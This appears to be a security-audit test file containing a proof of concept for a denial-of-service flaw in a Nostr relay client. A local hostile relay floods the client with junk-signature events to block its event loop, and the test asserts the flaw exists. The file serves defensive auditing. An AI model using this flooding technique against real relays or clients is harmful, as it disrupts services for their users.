// One hostile board relay (any of the public Nostr relays in the configuration, or anyone who
// publishes to them) can keep the page's only thread busy. RelayPool verifies every EVENT's Schnorr
// signature *before* it checks that the event matches the subscription's filter, accepts messages of
// any size, and has no per-relay budget. Events with a correct id and a bad signature cost the relay
// one SHA-256 each and the page a full Schnorr verification each. While the thread is busy the page
// runs no tick: no claim is sent again, no refund, no screen update. The pool's own promise ("one
// relay that is down, slow or lying changes nothing as long as one other relay works") does not
// hold.
//
// Run: node --test audit3/client/poc-board-relay-freezes-page.test.mjs   (local port 18961)
// This PoC asserts the bad behaviour; it fails once the fix is in place.
import { test } from "node:test";
import assert from "node:assert/strict";
import ws from "ws";
const WebSocketServer = ws.Server;
import { RelayPool, eventId } from "../../src/board/nostr.mjs";
import { KIND } from "../../src/board/events.mjs";

const PORT = 18961;

test("a single relay floods events that never match the filter and blocks the event loop", { timeout: 120_000 }, async () => {
  const N = 3000;
  const wss = new WebSocketServer({ port: PORT });
  // The hostile relay: answers every REQ with N events of another kind, each with a valid id and a
  // random signature (made in a fraction of a millisecond each).
  const junk = [];
  for (let i = 0; i < N; i++) {
    const e = { pubkey: "79be667ef9dcbbac55a06295ce870b07029bfcdb2dce28d959f2815b16f81798", created_at: 1, kind: 1, tags: [], content: `x${i}` };
    e.id = eventId(e);
    e.sig = "ab".repeat(64);
    junk.push(e);
  }
  wss.on("connection", (ws) => ws.on("message", (raw) => {
    const [type, sub] = JSON.parse(raw.toString());
    if (type !== "REQ") return;
    for (const e of junk) ws.send(JSON.stringify(["EVENT", sub, e]));
  }));
  const pool = new RelayPool([`ws://127.0.0.1:${PORT}`]);
  let got = 0;
  pool.subscribe([{ kinds: [KIND.ANNOUNCE], "#t": ["tidelock:market"] }], () => got++);

  // A 10 ms heartbeat stands for the page's timers (ticks every 10 s, the receipt polls, the UI).
  let last = Date.now(), worst = 0, beats = 0;
  const hb = setInterval(() => { const t = Date.now(); worst = Math.max(worst, t - last); last = t; beats++; }, 10);
  const t0 = Date.now();
  await new Promise((r) => setTimeout(r, 8000));
  clearInterval(hb);
  pool.close();
  wss.close();
  const elapsed = Date.now() - t0;
  console.log(`${N} junk events: longest stall of the event loop ${worst} ms; ${beats} heartbeats of ~${Math.round(elapsed / 10)} expected; events delivered ${got}`);
  assert.equal(got, 0, "none of the events was for the subscription");
  assert.ok(worst > 1000, `the thread was blocked for over a second at a time (${worst} ms)`);
});

